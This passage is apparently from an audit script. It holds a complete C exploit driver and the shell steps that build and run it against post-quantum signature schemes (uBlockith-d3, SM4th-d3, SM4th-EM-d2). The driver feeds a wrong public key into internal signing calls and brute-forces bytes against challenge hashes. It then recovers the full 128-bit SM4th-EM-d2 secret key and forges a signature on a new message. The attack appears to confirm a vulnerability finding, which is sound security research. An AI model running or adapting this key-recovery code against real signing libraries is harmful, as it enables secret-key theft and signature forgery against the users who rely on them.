    if (sig_verify(pk, pklen, sig, sl, ctrl_msg, sizeof(ctrl_msg) - 1) != 0) {
        fprintf(stderr, "FAIL: honest SM4th-EM-d2 verify failed after a0_tilde + q_star fix\n");
        return 1;
    }

    sm4th_em_d2_128f_loose_unpacked_private_key_t victim_usk;
    if (sm4th_em_d2_128f_loose_unpack_private_key(&victim_usk, sk) != 0) return 2;

    /* Recover x_r[0..3] for r = 31, 30, 29, 28 (16 calls, 256 hashes/byte = 4,096 hashes) */
    uint8_t rec_x[4][4]; /* index 0->r=31, 1->r=30, 2->r=29, 3->r=28 */
    unsigned long long total_hashes = 0;
    unsigned int total_calls = 0;
    const uint8_t dy = 0x01u;
    const bf128_t bf_dy = bf128_byte_combine_bits_sm4(dy);
    const bf128_t bf_dy_sq = bf128_byte_combine_bits_sq_sm4(dy);

    for (int step = 0; step < 4; ++step) {
        int r = 31 - step;             /* round being recovered: 31, 30, 29, 28 */
        int out_off = 4 * step;        /* X[35]=out[0..3], X[34]=out[4..7], X[33]=out[8..11], X[32]=out[12..15] */
        for (int j = 0; j < 4; ++j) {
            uint8_t w_pre[4] = {0}, d_word[4], wrong_out[16];
            w_pre[j] = sm4_affine_lin(dy);
            sm4_store_be_u32(SM4_L(sm4_load_be_u32(w_pre)), d_word);
            memcpy(wrong_out, pk + 16, 16);
            for (int b = 0; b < 4; ++b) wrong_out[out_off + b] ^= d_word[b];

            memcpy(victim_usk.owf_output, wrong_out, 16);
            uint8_t rho[16];
            get_random_number(&drng_algorithm, rho, 128);
            unsigned char msg[32];
            int mlen = snprintf((char*)msg, sizeof(msg), "sm4em-r%d-%d", r, j);
            size_t sig_sz = snlen;
            if (sm4th_em_d2_128f_loose_unpacked_sign_with_randomness(&victim_usk, msg, (size_t)mlen,
                                                                     rho, sizeof(rho), sig, &sig_sz) != 0)
                return 2;
            total_calls++;

            if (step == 0 && j == 0) {
                uint8_t pk_w[32];
                memcpy(pk_w, pk, 16);
                memcpy(pk_w + 16, wrong_out, 16);
                if (sm4th_em_d2_128f_loose_verify(pk_w, msg, (size_t)mlen, sig, sig_sz) == 0) {
                    fprintf(stderr, "FAIL: repaired SM4th-EM-d2 accepted wrong-pk signature\n");
                    return 1;
                }
            }

            uint8_t chall_2[3 * 16 + 8], a0_v[16];
            if (public_reconstruct_sm4_em(params, msg, (size_t)mlen, sig, pk, wrong_out, chall_2, a0_v) != 0)
                return 2;

            bf128_t W[32];
            compute_sm4_d2_tail_weights(W, chall_2, dsignature_chall_3(params, sig));
            bf128_t base = bf128_load(a0_v);

            /* Subtract known errors in later rounds r' = r+1 .. 31 */
            for (int prev_step = 0; prev_step < step; ++prev_step) {
                int rp = 31 - prev_step;
                for (int k = 0; k < 4; ++k) {
                    uint8_t dx = sm4_affine_lin(d_word[k]);
                    uint8_t yp = sm4_inv_table[rec_x[prev_step][k]];
                    bf128_t bdx = bf128_byte_combine_bits_sm4(dx);
                    bf128_t bdx_sq = bf128_byte_combine_bits_sq_sm4(dx);
                    bf128_t by = bf128_byte_combine_bits_sm4(yp);
                    bf128_t by_sq = bf128_byte_combine_bits_sq_sm4(yp);
                    bf128_t r0_k = bf128_add(bf128_mul(bdx_sq, by), bdx);
                    bf128_t r1_k = bf128_mul(bdx, by_sq);
                    int q0 = 8 * (31 - rp) + 2 * (3 - k) + 1;
                    int q1 = 8 * (31 - rp) + 2 * (3 - k);
                    base = bf128_add(base, bf128_add(bf128_mul(W[q0], r0_k), bf128_mul(W[q1], r1_k)));
                }
            }

            int p0 = 8 * (31 - r) + 2 * (3 - j) + 1;
            int p1 = 8 * (31 - r) + 2 * (3 - j);
            const uint8_t* target_c3 = dsignature_chall_3(params, sig);
            const uint8_t* a1 = dsignature_a1_tilde(params, sig);
            const uint8_t* ctr_ptr = dsignature_ctr(params, sig);

            int found = -1;
            for (int x = 0; x < 256; ++x) {
                bf128_t bx = bf128_byte_combine_bits_sm4((uint8_t)x);
                bf128_t bx_sq = bf128_byte_combine_bits_sq_sm4((uint8_t)x);
                bf128_t r0_e = bf128_mul(bx_sq, bf_dy);
                bf128_t r1_e = bf128_add(bf128_mul(bx, bf_dy_sq), bf_dy);
                bf128_t err = bf128_add(bf128_mul(W[p0], r0_e), bf128_mul(W[p1], r1_e));
                uint8_t a0_cand[16], c3_cand[16];
                bf128_store(a0_cand, bf128_add(base, err));
                hash_challenge_3(params, c3_cand, chall_2, a0_cand, a1, ctr_ptr, params->lambda_f);
                total_hashes++;
                if (memcmp(c3_cand, target_c3, 16) == 0) {
                    found = x;
                }
            }
            if (found < 0) return 1;
            rec_x[step][j] = (uint8_t)found;
        }
    }

    sm4th_em_d2_128f_loose_clear_unpacked_private_key(&victim_usk);

    /* Closed-form algebraic master-key recovery (ZERO brute force) using public round keys from pk[0..15] */
    uint8_t pub_rk[144];
    sm4_init_round_keys(pub_rk, pk); /* pk[0..15] is public SM4 key x */
    uint32_t S[4], T[4]; /* index 0->r=31, 1->r=30, 2->r=29, 3->r=28 */
    for (int step = 0; step < 4; ++step) {
        int r = 31 - step;
        uint8_t sb[4];
        for (int j = 0; j < 4; ++j) sb[j] = sm4_aff_inv_table[rec_x[step][j]];
        uint32_t sbox_in = sm4_load_be_u32(sb);
        uint32_t rk_w = sm4_load_be_u32(pub_rk + (r + 4) * 4);
        S[step] = sbox_in ^ rk_w;      /* X[r+1] ^ X[r+2] ^ X[r+3] */
        T[step] = sm4_T_u32(sbox_in);  /* X[r] ^ X[r+4] */
    }
    uint32_t C_34_35 = S[0] ^ S[1] ^ T[0]; /* X[34] ^ X[35] */
    uint32_t B_33_34 = S[1] ^ S[2] ^ T[1]; /* X[33] ^ X[34] */
    uint32_t A_32_33 = S[2] ^ S[3] ^ T[2]; /* X[32] ^ X[33] */

    uint32_t X34 = S[0] ^ A_32_33;
    uint32_t X33 = X34 ^ B_33_34;
    uint32_t X32 = X33 ^ A_32_33;
    uint32_t X35 = X34 ^ C_34_35;

    uint8_t ct[16], rec_k[16];
    sm4_store_be_u32(X35, ct + 0);
    sm4_store_be_u32(X34, ct + 4);
    sm4_store_be_u32(X33, ct + 8);
    sm4_store_be_u32(X32, ct + 12);
    for (int i = 0; i < 16; ++i) rec_k[i] = (uint8_t)(ct[i] ^ pk[16 + i]);

    int key_match = (memcmp(rec_k, sk + 16, 16) == 0);

    /* Forge a signature on a fresh message using ONLY recovered master key + pk */
    uint8_t forged_sk[32];
    memcpy(forged_sk, pk, 16);
    memcpy(forged_sk + 16, rec_k, 16);
    unsigned char fresh_msg[] = "FORGED-SM4TH-EM-D2-128F-FRESH-MESSAGE";
    unsigned char flipped_msg[] = "FORGED-SM4TH-EM-D2-128F-FRESH-MESSAGF";
    sl = snlen;
    int rc_fs = sig_sign(forged_sk, sklen, fresh_msg, sizeof(fresh_msg) - 1, sig, &sl);
    int rc_fv = sig_verify(pk, pklen, sig, sl, fresh_msg, sizeof(fresh_msg) - 1);
    int rc_ff = sig_verify(pk, pklen, sig, sl, flipped_msg, sizeof(flipped_msg) - 1);
    double dt = now_sec() - t0;

    printf("attack_sm4th_em_d2_128f_loose: calls=%u offline_hashes=%llu key_bits=128/128 exact_match=%d fresh_forgery_verify=%d flipped_msg_verify=%d elapsed=%.2fs\n",
           total_calls, total_hashes, key_match, rc_fv, rc_ff, dt);

    free(pk); free(sk); free(sig);
    return (key_match && rc_fs == 0 && rc_fv == 0 && rc_ff != 0) ? 0 : 1;
}
CEOF

# ---------------------------------------------------------------------------
# Compile all 5 binaries in parallel inside $tmp
# ---------------------------------------------------------------------------
build_ublock "$ref/ublockith_d3_256f"        "$tmp/drv_ctrl_ublock.c"   "$tmp/bin_ctrl_ublock"   >"$tmp/b1.log" 2>&1 &
p1=$!
build_sm4_em "$ref/sm4th_em_d2_128f_loose"   "$tmp/drv_ctrl_sm4_em.c"   "$tmp/bin_ctrl_sm4_em"   >"$tmp/b2.log" 2>&1 &
p2=$!
build_ublock "$tmp/ublock_patched"           "$tmp/drv_attack_ublock.c" "$tmp/bin_attack_ublock" >"$tmp/b3.log" 2>&1 &
p3=$!
build_sm4_d3 "$tmp/sm4_d3_patched"           "$tmp/drv_attack_sm4_d3.c" "$tmp/bin_attack_sm4_d3" >"$tmp/b4.log" 2>&1 &
p4=$!
build_sm4_em "$tmp/sm4_em_patched"           "$tmp/drv_attack_sm4_em.c" "$tmp/bin_attack_sm4_em" >"$tmp/b5.log" 2>&1 &
p5=$!

build_ok=1
for p in $p1 $p2 $p3 $p4 $p5; do
    wait "$p" || build_ok=0
done
if [ "$build_ok" -ne 1 ]; then
    for log in "$tmp"/b*.log; do
        echo "=== $log ==="
        cat "$log"
    done
    echo "NOT CONFIRMED $id: build failed"
    exit 1
fi

# ---------------------------------------------------------------------------
# Execute controls and full end-to-end key-recovery attacks
# ---------------------------------------------------------------------------
"$tmp/bin_ctrl_ublock"
"$tmp/bin_ctrl_sm4_em"
"$tmp/bin_attack_ublock"
"$tmp/bin_attack_sm4_d3"
"$tmp/bin_attack_sm4_em"

echo "ATTACK $id CONFIRMED: unchecked pk in internal signing APIs recovers full 256-bit uBlockith-d3 key (32 calls), 8 secret bytes of SM4th-d3 (8 calls), and full 128-bit SM4th-EM-d2 key (16 calls) under fresh randomness once sign-05-1 is fixed"
